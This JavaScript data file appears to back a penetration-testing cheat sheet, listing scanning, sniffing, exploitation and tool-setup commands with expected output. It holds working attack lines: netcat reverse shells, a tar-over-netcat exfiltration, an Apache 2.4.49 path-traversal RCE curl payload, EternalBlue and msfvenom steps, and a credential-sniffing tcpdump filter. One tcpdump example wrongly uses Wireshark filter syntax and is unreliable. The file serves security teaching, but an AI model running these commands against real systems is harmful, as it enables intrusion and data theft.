export const commandDatabase = {
  'Information Gathering': [
    {
      name: 'nmap',
      description: 'The standard for network discovery and security auditing.',
      syntax: 'nmap [Scan Type] [Options] {target specification}',
      useCases: ['Network Inventory', 'Vulnerability Scanning', 'Port Enumeration', 'OS Detection'],
      parameters: {
        '-sS': 'TCP SYN scan (stealthy, default)',
        '-sT': 'Connect scan (completes 3-way handshake)',
        '-sV': 'Probe open ports to determine service/version info',
        '-O': 'Enable OS detection',
        '-p-': 'Scan all 65535 ports',
        '-T[0-5]': 'Set timing template (higher is faster)',
        '--script': 'Run specific NSE scripts'
      },
      tips: [
        'Use -T4 for modern networks; -T2 or lower for evasion.',
        'Always use -oA to save output in all formats for documentation.',
        'Combine --min-rate 1000 to speed up large scans but risk accuracy.'
      ],
      examples: [
        {
          cmd: 'nmap -sS -sV -O -p- -T4 192.168.1.10 -oA initial_scan',
          desc: 'Full Stealth Audit',
          scenario: 'Black-box assessment: Map target OS and all running services stealthily.',
          expectedOutput: 'PORT    STATE SERVICE     VERSION\n22/tcp  open  ssh         OpenSSH 7.6p1\n80/tcp  open  http        Apache 2.4.29\nOS details: Linux 4.15 - 5.6'
        },
        {
          cmd: 'nmap --script "vuln and not DoS" 192.168.1.10',
          desc: 'Safe Vulnerability Scan',
          scenario: 'Checking for CVEs without crashing services (DoS scripts excluded).',
          expectedOutput: '| ssl-heartbleed: \n|   VULNERABLE:\n|   The Heartbleed Bug is a serious vulnerability...'
        },
        {
          cmd: 'nmap -sn 192.168.1.0/24',
          desc: 'Ping Sweep',
          scenario: 'Identify live hosts on a subnet without scanning ports.',
          expectedOutput: 'Nmap scan report for 192.168.1.1\nHost is up (0.0020s latency).'
        },
        {
          cmd: 'nmap -sU --top-ports 100 192.168.1.10',
          desc: 'UDP Scan',
          scenario: 'Checking common UDP services like DNS, SNMP, and DHCP.',
          expectedOutput: '53/udp open  domain\n161/udp open  snmp'
        },
        {
          cmd: 'nmap -f -D RND:10 192.168.1.10',
          desc: 'Firewall Evasion',
          scenario: 'Fragmenting packets (-f) and using decoys (-D) to bypass IDS/firewalls.',
          expectedOutput: 'Scan results appear normal, but IDS logs show traffic from multiple IPs.'
        }
      ]
    },
    {
      name: 'masscan',
      description: 'The fastest Internet port scanner, capable of scanning the entire Internet in under 6 minutes.',
      syntax: 'masscan [options] -p ports range',
      useCases: ['Large-scale Enumeration', 'Internet-wide Research'],
      parameters: {
        '--rate': 'Packets per second (e.g., 100000)',
        '-p': 'Ports to scan (comma separated or ranges)',
        '--adapter-ip': 'Source IP address for packets',
        '--router-mac': 'Gateway MAC address'
      },
      tips: [
        'Requires a high-bandwidth connection for high rates.',
        'Masscan has its own TCP/IP stack; ensure OS firewall doesn\'t block returns.',
        'Does not grab banners by default; use nmap for detailed follow-up.'
      ],
      examples: [
        {
          cmd: 'masscan -p80,443 10.0.0.0/8 --rate=10000',
          desc: 'High-Speed Web Discovery',
          scenario: 'Scanning an entire Class A private network for web servers.',
          expectedOutput: 'Discovered open port 80/tcp on 10.1.2.3\nDiscovered open port 443/tcp on 10.1.2.4'
        },
        {
          cmd: 'masscan -pU:53 192.168.0.0/16 --rate=5000',
          desc: 'UDP DNS Discovery',
          scenario: 'Finding DNS servers across a large internal network.',
          expectedOutput: 'Discovered open port 53/udp on 192.168.45.2'
        }
      ]
    },
    {
      name: 'theharvester',
      description: 'E-mail, subdomain and people names harvester.',
      syntax: 'theHarvester -d [domain] -b [source] [options]',
      useCases: ['OSINT', 'Email Enumeration', 'Subdomain Discovery'],
      parameters: {
        '-d': 'Domain to search or company name',
        '-b': 'Data source (google, bing, linkedin, all)',
        '-l': 'Limit the number of results to work with',
        '-f': 'Save the results into an HTML and XML file'
      },
      tips: [
        'Combine sources (-b all) for maximum coverage.',
        'Use API keys in etc/api-keys.yaml for deeper searches (Shodan, Hunter.io).',
        'Be aware of rate limiting from search engines.'
      ],
      examples: [
        {
          cmd: 'theHarvester -d example.com -b google,linkedin -l 500',
          desc: 'Corporate Reconnaissance',
          scenario: 'Gathering email addresses/names for social engineering prep.',
          expectedOutput: '[+] Emails found: 15\n[+] Hosts found: 8\n[+] Users found: 22'
        },
        {
          cmd: 'theHarvester -d target.com -b crtsh',
          desc: 'Certificate Transparency Search',
          scenario: 'Finding subdomains via SSL transparency logs (highly effective).',
          expectedOutput: 'admin.target.com\ndev.target.com\nvpn.target.com'
        }
      ]
    },
    {
      name: 'amass',
      description: 'In-depth attack surface mapping and asset discovery.',
      syntax: 'amass enum -d [domain] [options]',
      useCases: ['Subdomain Enumeration', 'ASN Mapping', 'Infrastructure Auditing'],
      parameters: {
        'enum': 'Perform enumerations and network mapping',
        '-active': 'Enable active recon methods (DNS zone transfers, etc.)',
        '-brute': 'Perform brute force subdomain enumeration',
        '-w': 'Path to a different wordlist file'
      },
      tips: [
        'Amass is resource-intensive; run on a VPS if possible.',
        'Config file is crucial for API keys (VirusTotal, SecurityTrails).',
        'Use the "viz" subcommand to generate graph visualizations.'
      ],
      examples: [
        {
          cmd: 'amass enum -d example.com -active -brute',
          desc: 'Comprehensive Enumeration',
          scenario: 'Mapping an entire organization\'s external DNS footprint.',
          expectedOutput: '(Output streams findings continuously)\n[Google] www.example.com 172.217.1.1\n[Brute Force] staging.example.com 192.168.1.50'
        },
        {
          cmd: 'amass intel -asn 12345',
          desc: 'ASN Reconnaissance',
          scenario: 'Finding all domains hosted within a specific Autonomous System Number.',
          expectedOutput: 'example.com\nrelated-company.net\nsubsidiary.org'
        }
      ]
    }
  ],
  'Networking': [
    {
      name: 'tcpdump',
      description: 'Command-line packet analyzer.',
      syntax: 'tcpdump [options] [filter expression]',
      useCases: ['Traffic Analysis', 'Troubleshooting', 'Packet Capture'],
      parameters: {
        '-i': 'Interface to listen on',
        '-n': 'Don\'t resolve hostnames (faster)',
        '-w': 'Write raw packets to file',
        '-A': 'Print each packet in ASCII',
        '-X': 'Print each packet in hex and ASCII'
      },
      tips: [
        'Always filter! Capturing everything on a busy link fills disk fast.',
        'Use -s0 (snaplen 0) to capture full packet contents, not just headers.',
        'Combine with grep when viewing live (e.g., tcpdump ... | grep "Pass").'
      ],
      examples: [
        {
          cmd: 'tcpdump -i eth0 -n "dst port 80 and src net 192.168.1.0/24" -w capture.pcap',
          desc: 'Capture Specific HTTP Traffic',
          scenario: 'Isolating suspicious HTTP traffic from a specific local subnet.',
          expectedOutput: 'tcpdump: listening on eth0, link-type EN10MB (Ethernet), capture size 262144 bytes'
        },
        {
          cmd: 'tcpdump -A -i eth0 "tcp port 80 and (tcp[((tcp[12:1] & 0xf0) >> 2):4] = 0x504f5354)"',
          desc: 'Sniff HTTP POST Requests',
          scenario: 'Capturing cleartext credentials submitted via HTTP POST.',
          expectedOutput: '...POST /login.php HTTP/1.1... user=admin&pass=Secret123'
        },
        {
          cmd: 'tcpdump -i eth0 icmp',
          desc: 'Monitor Ping Traffic',
          scenario: 'Troubleshooting connectivity or detecting ICMP tunnels.',
          expectedOutput: '14:22:11.534 IP 192.168.1.5 > 192.168.1.1: ICMP echo request, id 123, seq 1, length 64'
        },
        {
          cmd: 'tcpdump -r capture.pcap "tcp.flags.syn == 1 and tcp.flags.ack == 0"',
          desc: 'Analyze SYN Flood',
          scenario: 'Reading a pcap file to count SYN packets (DoS analysis).',
          expectedOutput: 'List of initial connection attempts.'
        }
      ]
    },
    {
      name: 'netcat (nc)',
      description: 'The TCP/IP Swiss army knife.',
      syntax: 'nc [options] [host] [port]',
      useCases: ['Port Scanning', 'File Transfer', 'Reverse Shells', 'Banner Grabbing'],
      parameters: {
        '-l': 'Listen mode',
        '-p': 'Local port',
        '-v': 'Verbose',
        '-n': 'Numeric-only IP addresses',
        '-u': 'UDP mode',
        '-e': 'Program to execute after connection (dangerous)'
      },
      tips: [
        'On many modern systems, the -e flag is removed for security. Use named pipes instead.',
        'Great for quick banner grabbing: nc -v target.com 80',
        'Use with dd or tar for piping file transfers.'
      ],
      examples: [
        {
          cmd: 'nc -zv 192.168.1.5 20-80',
          desc: 'Port Range Scan',
          scenario: 'Quickly verifying open ports without Nmap.',
          expectedOutput: 'Connection to 192.168.1.5 22 port [tcp/ssh] succeeded!'
        },
        {
          cmd: 'nc -l -p 4444 > received.iso',
          desc: 'File Receiver',
          scenario: 'Setting up a listener to receive exfiltrated data.',
          expectedOutput: '(Silent wait until connection closes)'
        },
        {
          cmd: 'tar cf - /secret | nc 192.168.1.10 4444',
          desc: 'Directory Exfiltration',
          scenario: 'Streaming an archived directory over the network.',
          expectedOutput: '(Data stream)'
        },
        {
          cmd: 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 1234 >/tmp/f',
          desc: 'Reverse Shell (No -e)',
          scenario: 'Standard reverse shell when netcat lacks the -e flag.',
          expectedOutput: 'Interactive shell on the attacker machine.'
        }
      ]
    },
    {
      name: 'wireshark',
      description: 'Interactive network protocol analyzer.',
      syntax: 'wireshark [options] [infile]',
      useCases: ['Deep Packet Inspection', 'Protocol Analysis', 'Malware Traffic Analysis'],
      parameters: {
        '-i': 'Interface to capture from',
        '-k': 'Start capturing immediately',
        '-Y': 'Display filter (post-capture)',
        '-f': 'Capture filter (pre-capture)'
      },
      tips: [
        'Use "Follow TCP Stream" to reconstruct data exchanges.',
        'Coloring rules help visualize different protocols instantly.',
        'tshark is the command-line equivalent for scripting/remote use.'
      ],
      examples: [
        {
          cmd: 'tshark -i eth0 -Y "http.request.method == POST"',
          desc: 'CLI HTTP Monitor',
          scenario: 'Monitoring POST requests from the command line.',
          expectedOutput: 'Capturing on \'eth0\'... 123 10.10.10.5 -> 1.1.1.1 HTTP POST /api/v1/login'
        },
        {
          cmd: 'wireshark -k -i eth0 -f "host 192.168.1.50"',
          desc: 'Live Targeted Analysis',
          scenario: 'Launching GUI to analyze traffic to/from a specific host in real-time.',
          expectedOutput: '(Opens GUI window)'
        }
      ]
    }
  ],
  'Exploitation': [
    {
      name: 'metasploit',
      description: 'Advanced exploitation framework.',
      syntax: 'msfconsole [options]',
      useCases: ['Exploit Development', 'Payload Generation', 'Post-Exploitation'],
      parameters: {
        '-q': 'Quiet mode (no banner)',
        '-r': 'Execute a resource file (script)',
        '-x': 'Execute commands directly'
      },
      tips: [
        'Use "search type:exploit platform:windows" to filter results.',
        'Always set "setg" for global variables like RHOSTS or LHOST.',
        'The "check" command can often verify vulnerability without exploiting.'
      ],
      examples: [
        {
          cmd: 'use exploit/windows/smb/ms17_010_eternalblue\nset RHOSTS 192.168.1.50\nset LHOST tun0\nexploit',
          desc: 'EternalBlue Exploitation',
          scenario: 'Compromising unpatched Windows 7 via SMB.',
          expectedOutput: 'Meterpreter session 1 opened (10.10.14.2:4444 -> 192.168.1.50:49152)'
        },
        {
          cmd: 'msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.2 LPORT=4444 -f exe -o payload.exe',
          desc: 'Payload Generation',
          scenario: 'Creating a malicious executable to bypass antivirus (basic).',
          expectedOutput: 'Saved as: payload.exe'
        },
        {
          cmd: 'use post/multi/recon/local_exploit_suggester\nset SESSION 1\nrun',
          desc: 'Privilege Escalation Suggestion',
          scenario: 'Scanning an established session for local exploits to get root/system.',
          expectedOutput: '[+] 10.10.10.10 - exploit/linux/local/cve_2021_4034_pwnkit appears to be a likely candidate.'
        }
      ]
    },
    {
      name: 'searchsploit',
      description: 'Command line search tool for Exploit-DB.',
      syntax: 'searchsploit [term]',
      useCases: ['Vulnerability Research', 'Offline Exploit Lookup'],
      parameters: {
        '-m': 'Mirror (copy) exploit to current directory',
        '-x': 'Examine (read) exploit',
        '-w': 'Show URL to Exploit-DB'
      },
      tips: [
        'Update regularly with "searchsploit -u".',
        'Use specific version numbers for accurate results.',
        'Always read the code! Many exploits need manual IP/port adjustments.'
      ],
      examples: [
        {
          cmd: 'searchsploit "Apache 2.4" --exclude="DoS"',
          desc: 'Find RCE Exploits',
          scenario: 'Finding usable exploits for Apache excluding crash-only scripts.',
          expectedOutput: 'Apache 2.4.49 - Path Traversal & RCE (CVE-2021-41773)'
        },
        {
          cmd: 'searchsploit -m 42069',
          desc: 'Mirror Exploit Code',
          scenario: 'Copying exploit ID 42069 to workspace.',
          expectedOutput: 'Exploit: Linux/Local/42069.c copied to ./42069.c'
        }
      ]
    }
  ],
  'Git & Dev Ops': [
    {
      name: 'git',
      description: 'Distributed version control system.',
      syntax: 'git [command] [options]',
      useCases: ['Source Code Management', 'Tool Installation', 'Collaboration'],
      parameters: {
        'clone': 'Clone a repository into a new directory',
        'pull': 'Fetch from and integrate with another repository or a local branch',
        'commit': 'Record changes to the repository',
        'push': 'Update remote refs along with associated objects'
      },
      tips: [
        'Use --depth 1 when cloning large repos to save bandwidth/space.',
        'Always check .gitignore before adding files to avoid committing secrets.',
        'Use git stash to save work temporarily without committing.'
      ],
      examples: [
        {
          cmd: 'git clone --depth 1 https://github.com/danielmiessler/SecLists.git',
          desc: 'Lightweight Clone',
          scenario: 'Downloading a massive wordlist repository without full history.',
          expectedOutput: 'Cloning into \'SecLists\'... done.'
        },
        {
          cmd: 'git remote add origin https://github.com/user/repo.git',
          desc: 'Add Remote',
          scenario: 'Connecting a local folder to a GitHub repository.',
          expectedOutput: '(No output on success)'
        },
        {
          cmd: 'git log --oneline --graph --all',
          desc: 'Visual History',
          scenario: 'Viewing commit history tree in terminal.',
          expectedOutput: '* a1b2c3d (HEAD -> main) Update README.md\n* 4e5f6g7 Initial commit'
        }
      ]
    },
    {
      name: 'dkms',
      description: 'Dynamic Kernel Module Support Framework.',
      syntax: 'dkms [action] [module/version]',
      useCases: ['WiFi Drivers', 'VirtualBox Modules', 'Custom Kernel Modules'],
      parameters: {
        'install': 'Install the module',
        'remove': 'Remove the module',
        'status': 'Check module status',
        'build': 'Compile the module'
      },
      tips: [
        'Essential for installing Realtek WiFi drivers (e.g., rtl8812au) for monitor mode.',
        'Requires kernel headers: apt install linux-headers-$(uname -r).',
        'Rebuilds modules automatically on kernel updates.'
      ],
      examples: [
        {
          cmd: 'dkms status',
          desc: 'Check Modules',
          scenario: 'Verifying if custom WiFi drivers are installed.',
          expectedOutput: 'rtl8812au, 5.6.4.2, 5.10.0-kali7-amd64, x86_64: installed'
        },
        {
          cmd: 'dkms install -m rtl8812au -v 5.6.4.2',
          desc: 'Install Driver',
          scenario: 'Installing a WiFi driver for packet injection support.',
          expectedOutput: 'DKMS: install completed.'
        }
      ]
    }
  ],
  'Network Workflows': [
    {
      name: 'Penetration Testing Chain',
      description: 'End-to-end workflow for a standard network assessment.',
      syntax: 'Multi-stage Process',
      useCases: ['Black Box Testing', 'CTF Challenges', 'Vulnerability Assessment'],
      parameters: {},
      tips: [
        'Document every step.',
        'Never rush reconnaissance.',
        'Have backup tools ready (e.g., if Nmap fails, try Masscan).'
      ],
      examples: [
        {
          cmd: 'Step 1: Recon\nnmap -sn 192.168.1.0/24 -oA ping_sweep',
          desc: '1. Host Discovery',
          scenario: 'Identify live hosts on the target subnet.',
          expectedOutput: 'List of active IP addresses.'
        },
        {
          cmd: 'Step 2: Enumeration\nnmap -sC -sV -p- 192.168.1.10 -oA target_scan',
          desc: '2. Service Scan',
          scenario: 'Detailed scan of identified target for versions and scripts.',
          expectedOutput: 'Port 80: Apache 2.4.49, Port 445: SMB Windows 10'
        },
        {
          cmd: 'Step 3: Vulnerability Check\nsearchsploit "Apache 2.4.49"',
          desc: '3. Research',
          scenario: 'Checking identified versions for public exploits.',
          expectedOutput: 'Exploit found: Path Traversal / RCE'
        },
        {
          cmd: 'Step 4: Exploitation\ncurl -v "http://192.168.1.10/cgi-bin/.%2e/%2e%2e/%2e%2e/bin/sh" -d "echo Content-Type: text/plain; echo; id"',
          desc: '4. Exploitation',
          scenario: 'Executing the RCE payload to confirm code execution.',
          expectedOutput: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)'
        },
        {
          cmd: 'Step 5: Persistence\nnc -e /bin/bash 10.10.10.5 4444',
          desc: '5. Reverse Shell',
          scenario: 'Establishing a stable connection back to attacker machine.',
          expectedOutput: 'Connection received on 10.10.10.5 4444'
        }
      ]
    }
  ],
  'Git & GitHub Workflows': [
    {
      name: 'Tool Installation & Management',
      description: 'Workflow for managing security tools from GitHub.',
      syntax: 'Multi-stage Process',
      useCases: ['Environment Setup', 'Tool Updates', 'Dependency Management'],
      parameters: {},
      tips: [
        'Use virtual environments (venv) for Python tools to avoid conflicts.',
        'Check "requirements.txt" immediately after cloning.'
      ],
      examples: [
        {
          cmd: 'git clone https://github.com/SecureAuthCorp/impacket.git /opt/impacket',
          desc: '1. Clone Repository',
          scenario: 'Downloading the Impacket library to /opt.',
          expectedOutput: 'Cloning into \'/opt/impacket\'...'
        },
        {
          cmd: 'cd /opt/impacket && python3 -m venv venv && source venv/bin/activate',
          desc: '2. Virtual Env Setup',
          scenario: 'Creating an isolated Python environment.',
          expectedOutput: '(venv) user@kali:/opt/impacket$'
        },
        {
          cmd: 'pip install -r requirements.txt && python3 setup.py install',
          desc: '3. Install Dependencies',
          scenario: 'Installing required libraries and the tool itself.',
          expectedOutput: 'Successfully installed impacket-0.9.24'
        },
        {
          cmd: 'git pull origin master',
          desc: '4. Update Tool',
          scenario: 'Updating the tool months later to get new features.',
          expectedOutput: 'Updating a1b2c..d3e4f\nFast-forward'
        }
      ]
    }
  ]
};